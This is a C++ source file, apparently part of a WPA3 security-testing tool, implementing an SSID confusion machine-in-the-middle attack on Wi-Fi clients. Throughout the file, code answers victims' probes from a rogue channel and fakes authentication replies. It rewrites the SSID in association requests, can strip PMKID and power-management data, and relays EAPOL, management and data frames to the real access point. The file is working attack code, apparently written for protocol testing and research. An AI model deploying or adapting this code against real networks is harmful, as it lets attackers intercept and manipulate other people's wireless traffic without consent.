#include "attacks/components/sniffer_helper.h"
#include "attacks/mc_mitm/mc_mitm.h"
#include "attacks/mc_mitm/ssid_confusion/ssid_helper.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/radiotap_defs.h"
#include "system/hw_capabilities.h"

namespace wpa3_tester::ssid_confusion {
using namespace std;

void SsidConfusion::send_to_real(const frame_raw_t &raw) const {
	sock_real->send(ensure_radiotap(raw), netconfig.real_channel);
}

// response to all clients
FrameProcess SsidConfusion::handle_probe(const MacAddr addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() == dot11::MGMT_PROBE_RESP) { return STOP; }
	if(h->subtype() != dot11::MGMT_PROBE_REQ) { return CONTINUE; }
	const bool directed = h->addr1 == MacAddr(ap.get(SK::mac));
	const bool wildcard = h->addr1 == MacAddr::broadcast();
	if(!directed && !wildcard) { return STOP; }
	frame_raw_t resp = probe_resp;
	const uint16_t prt_len = radiotap::get_rt_len(resp);
	if(resp.size() >= prt_len + offsetof(dot11::MgmtHdr, addr1) + 6) {
		ranges::copy(addr2.bytes, resp.begin() + static_cast<ptrdiff_t>(prt_len + offsetof(dot11::MgmtHdr, addr1)));
	}
	send_to_rogue(resp);
	display_traffic(raw, "Rogue channel", " -- Replied");
	if(addr2 == MacAddr(sta.get(SK::mac)) && client_state.get_state() < ClientState::Authenticated) {
		client_state.update_state(ClientState::Finding);
	}
	return STOP;
}

FrameProcess SsidConfusion::handle_open_auth(const MacAddr &addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AuthFixed)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT || h->subtype() != dot11::MGMT_AUTH) { return CONTINUE; }
	if(client_state.get_state() >= ClientState::GotMitm) { return STOP; }
	const uint8_t *p = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
	//TODO create Auth in net_parser to simplify
	const auto alg = static_cast<dot11::AuthAlg>(p[0] | (uint16_t{ p[1] } << 8));
	const auto seq = static_cast<dot11::AuthSeq>(p[2] | (uint16_t{ p[3] } << 8));
	if(alg == dot11::AUTH_ALG_OPEN && seq == dot11::AUTH_SEQ_REQ) {
		const auto resp = dot11::make_auth(addr2,
			rogue_ap->get(SK::mac),
			rogue_ap->get(SK::mac),
			dot11::AUTH_ALG_OPEN,
			dot11::AUTH_SEQ_RESP,
			dot11::STATUS_SUCCESS);
		send_to_rogue(ensure_radiotap(resp));
	}
	// relay to real AP (Open for AP state, SAE for full exchange)
	auto relayed = ensure_radiotap(raw);
	rewrite_bssid_in_frame(relayed, ap.get(SK::mac));
	send_to_real(relayed);
	display_traffic(raw, "Rogue channel", " -- Relayed to real");
	client_state.update_state(ClientState::Authenticated);
	return STOP;
}

FrameProcess SsidConfusion::handle_assoc_request(const MacAddr &addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() != dot11::MGMT_ASSOC_REQ && h->subtype() != dot11::MGMT_REASSOC_REQ) { return CONTINUE; }
	auto full_radiotap = ensure_radiotap(raw);
	rewrite_ssid_in_frame(full_radiotap, "WrongNet"); //TODO hardcoded
	if(strip_pmkid_in_assoc) { strip_pmkid_from_rsn_ie(full_radiotap); }
	strip_power_mgmt_caps(full_radiotap);
	send_synth_assoc_resp(addr2);
	if(client_state.get_state() >= ClientState::Associated) {
		display_traffic(raw, "Rogue channel", " -- AssocReq re-relay to real");
		send_to_real(full_radiotap);
		return STOP;
	}
	display_traffic(raw, "Rogue channel", " -- MitMing (relay to real)");
	client_state.update_state(ClientState::Associated);
	send_to_real(full_radiotap);
	return STOP;
}

void SsidConfusion::handle_rx_rogue_chan(const frame_raw_t &raw) {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return; }
	const uint16_t freq = radiotap::get_channel_freq(raw, rt_len);
	if(freq && freq != dot11::channel_to_freq(netconfig.rogue_channel)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	const auto [addr1, addr2] = get_addrs(raw);
	power_mgmt_response_rogue(addr2, raw);
	if(h->type() == dot11::TYPE_CTRL) { return; }
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_BEACON) { return; }
#define SOLVE_OR_CONTINUE(handle_fun)                                                                                  \
	if(handle_fun) return;
	SOLVE_OR_CONTINUE(handle_probe(addr2, raw))
	if(handle_open_auth(addr2, raw)) { return; }
	SOLVE_OR_CONTINUE(handle_assoc_request(addr2, raw))
	SOLVE_OR_CONTINUE(handle_eapol_rogue(addr2, raw))
#undef SOLVE_OR_CONTINUE
	if(handle_mgmt_action_rogue(addr2, raw)) { return; }
	if(addr2 == MacAddr(sta.get(SK::mac))) {
		handle_disconnect_rogue(raw);
		if(h->type() == dot11::TYPE_DATA && client_state.get_state() >= ClientState::Associated &&
			client_state.get_state() < ClientState::GotMitm) {
			client_state.update_state(ClientState::GotMitm);
		}
		const auto eap = components::eap_description_raw(raw);
		display_traffic(raw, "Rogue channel", (eap.empty() ? "" : " [" + eap + "]") + " -- MitM'ing");
		send_to_real(raw);
	}
}

FrameProcess SsidConfusion::handle_eapol_rogue(const MacAddr addr2, const frame_raw_t &raw) const {
	if(addr2 == MacAddr(sta.get(SK::mac)) && is_eapol(raw)) {
		const auto msg = get_eapol_msg_num(raw);
		if(msg == EapolMsg::Msg1 || msg == EapolMsg::Msg3) { return STOP; }
		if(msg == EapolMsg::Msg2 || msg == EapolMsg::Msg4) { return CONTINUE; }
		display_traffic(raw, "Rogue channel", " STA -> AP  -- MitM'ing");
		send_to_real(raw);
		return STOP;
	}
	return CONTINUE;
}

FrameProcess SsidConfusion::handle_mgmt_action_rogue(const MacAddr addr2, const frame_raw_t &raw) const {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT || h->subtype() != dot11::MGMT_ACTION) { return CONTINUE; }
	if(addr2 != MacAddr(sta.get(SK::mac))) { return CONTINUE; }
	display_traffic(raw, "Rogue channel", " MGMT_ACTION -- relay to real");
	send_to_real(raw);
	return STOP;
}
}
